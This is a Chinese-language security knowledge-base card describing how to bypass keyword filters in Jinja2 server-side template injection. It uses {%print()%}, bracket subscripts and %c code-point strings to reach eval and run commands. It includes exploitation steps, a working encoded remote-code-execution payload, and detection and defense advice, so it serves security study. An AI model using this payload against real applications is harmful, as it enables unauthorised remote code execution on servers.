---
id: web-generic-ssti-jinja2-print-percent-c-globals-eval
title: Jinja2 SSTI 黑名单绕过：{%print()} 配 %c 数字码点构造 __globals__/__builtins__/eval 调用链
type: scenario
domain: web
path: web/generic/ssti
technique: ssti-jinja2-print-percent-c-globals-eval
tags:
- web
- ssti
- jinja2
- waf-bypass
- python
- rce
- char-format
- string-construction
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1175
  verified_at: '2026-12-13T17:25:13+08:00'
  notes: 已对照原文全文与全部截图核对：WAF 正则、fenjing 生成的 {%print()} + %c 码点 payload、flag 回显均一致；原文工具输出为 lipsum.__globals__["eval"] 直取，卡内已注明 __builtins__ 一层为版本变体并本地验证；已把"引号"精确为"双引号"（原文 WAF 禁单引号）。
url: /docs/web/generic/ssti/web-generic-ssti-jinja2-print-percent-c-globals-eval/
draft: false
kb_aliases:
- Jinja2 SSTI WAF 绕过
- '{%print()} 绕过双花括号过滤'
- '%c 字符码构造属性名'
- 无下划线无点号 SSTI
- lipsum globals eval
- 空格过滤 SSTI
- fenjing 生成 payload
---

## 一句话结论

当 Jinja2 模板输入被黑名单过滤 `{{`、`.`、`_`、空格以及 `class/init/globals/exec/system` 等关键字，但放行单个 `{`、`%`、`[`、`]`、双引号、逗号与数字时，可以用 `{%print(表达式)%}` 代替 `{{ }}` 求值、用字典下标 `obj["..."]` 代替点号访问、用 `"%c"*N % (码点,...)` 在服务端拼出 `__globals__`、`__builtins__`、`eval` 等字符串，从而在请求原文不出现下划线和被禁关键字的情况下取到 `eval` 并执行命令。

## 原理

- **两种语法块**：Jinja2 的表达式块是 `{{ ... }}`，语句块是 `{% ... %}`。WAF 只把 `{{` 当作 SSTI 特征时，`{%print(7*7)%}` 仍会被模板引擎求值并把结果输出。
- **下标替代点号**：Jinja2 对 `obj[key]` 先按 `__getitem__` 取值，失败后回退 `getattr`。因此 `lipsum["__globals__"]` 等价于 `lipsum.__globals__`，`lipsum["__globals__"]["__builtins__"]["eval"]` 等价于点号链，但请求里不出现 `.`。
- **`%c` 数字码点构造字符串**：Python/Jinja 的 `%` 格式化支持 `%c`，把整数码点转成字符。`("%c"*11) % (95,95,103,108,111,98,97,108,115,95,95)` 在服务端求值得到 `__globals__`；`("%c"*12)%(95,95,98,117,105,108,116,105,110,115,95,95)` 得到 `__builtins__`；`("%c"*4)%(101,118,97,108)` 得到 `eval`。原始请求中只有数字、`%`、引号、括号和逗号，不出现下划线，也不出现 `globals`/`eval` 等关键字。
- **待执行代码同样编码**：把 `__import__('os').popen('id').read()` 逐字符转成码点元组，作为 `eval` 的参数；服务端先做 `%c` 格式化再调用，WAF 看到的是纯数字序列。
- **为什么成立**：黑名单是对请求原文做子串/正则匹配，而模板引擎的求值发生在过滤之后；格式化、下标、语句块三种正常语言特性组合，足以在极小字符集内重建任意属性链与代码字符串。
- **工具化**：fenjing 等工具会针对给定 WAF 函数自动搜索这类 payload；原文的成功请求即由工具生成，并在目标上回显了文件内容。

## 触发条件

- 用户输入被拼接进 Jinja2 模板（如 `Template("hello " + name)`、`render_template_string`）。
- 过滤是对原始字符串的正则/子串黑名单：禁 `{{`、`.`、`_`、空格或常见利用链关键字，但未禁用 `{% %}`、`[]`、`%c` 格式化、数字与双引号。
- 模板上下文存在 `lipsum`、`cycler`、`config`、`request` 等可访问对象，且未启用 Jinja2 SandboxedEnvironment。
- 服务端内置 `eval` 可达（非受限 builtins）。

## 利用步骤

1. 探测过滤：`{{7*7}}` 被拦，`{%print(7*7)%}` 返回 49，说明只过滤了表达式块或关键字。
2. 用码点表达式生成 `__globals__`、`__builtins__`、`eval` 三个字符串（见 PoC 的括号内元组）。
3. 把要执行的 Python 代码也转成码点元组，用 `"%c"*N % (...)` 表示。
4. 拼成 `{%print((lipsum[G][B])[E](C))%}` 提交；其中 G/B/E/C 均为上述格式化表达式。若 `lipsum.__globals__` 中直接存在目标函数名，也可省去 `__builtins__` 一层（取决于 Jinja2/Python 版本）。
5. 无回显时改用 `popen(...).read()` 以外的 `os.system`/外带方式，或换 `cycler`/`request.application` 等其他对象；也可用 fenjing 按 WAF 自动搜索。

## PoC

```jinja2
{%print((lipsum[("%c"*11)%(95,95,103,108,111,98,97,108,115,95,95)][("%c"*12)%(95,95,98,117,105,108,116,105,110,115,95,95)])[("%c"*4)%(101,118,97,108)](("%c"*35)%(95,95,105,109,112,111,114,116,95,95,40,39,111,115,39,41,46,112,111,112,101,110,40,39,105,100,39,41,46,114,101,97,100,40,41)))%}
```

- 该结构在本地 Jinja2 3.1.2 / Python 3 环境以无害命令 `id` 验证可回显；`__builtins__` 这一层在常见 Python 3 的模块全局中是 `builtins` 字典，直接取 `["eval"]` 会得到 Undefined。
- 原始工具输出中的序列直接写 `lipsum.__globals__["eval"]`，不经过 `__builtins__`，属于依赖具体 Jinja2/Python 版本的变体；复现时以目标环境为准逐层试探。

## 变体与关联

- 变体：用 `attr` 过滤器替代下标，如 `lipsum|attr("__globals__")`（前提是 `attr` 未被过滤）；或用 `request["application"]["__globals__"]` 等其他入口对象。
- 变体：关键字被过滤但下划线可用时，可用字符串拼接 `'__glo''bals__'` 或 `|join` 构造属性名，参见既有字符串拼接类 SSTI 绕过卡。
- 关联：[[web-generic-ssti-waf-string-concat-eq-globals-bypass]]（相邻字符串字面量拼接 + `__eq__` 取 globals，机制不同）、[[web-generic-ssti-engine-identification-decision-tree-errors]]（先识别引擎）。
- 边界：启用 Jinja2 sandbox、对模板输入做 AST/白名单校验、禁用 `eval`/危险内置、或 WAF 对 `{%`、`%c`、`[]` 也做语义检测时，本链不成立或需要换链。

## 检测与防御

- 根因：不要把用户输入拼接成模板源码；使用 `render_template` 与固定模板，变量仅作为数据传入。
- 引擎侧：启用 Jinja2 SandboxedEnvironment，限制可调用对象与属性访问；对模板源码做 AST 校验而非子串黑名单。
- 检测：请求中出现 `{%print`、`%c` 与大量十进制码点元组、`lipsum`/`cycler`/`__globals__` 的编码变体；同一参数短时间内大量畸形模板尝试。
- 防御：WAF 规则同时覆盖 `{{`、`{%`、`%c` 格式化与属性链特征；对输出做异常长度/内容告警；关闭不必要的模板内建全局。
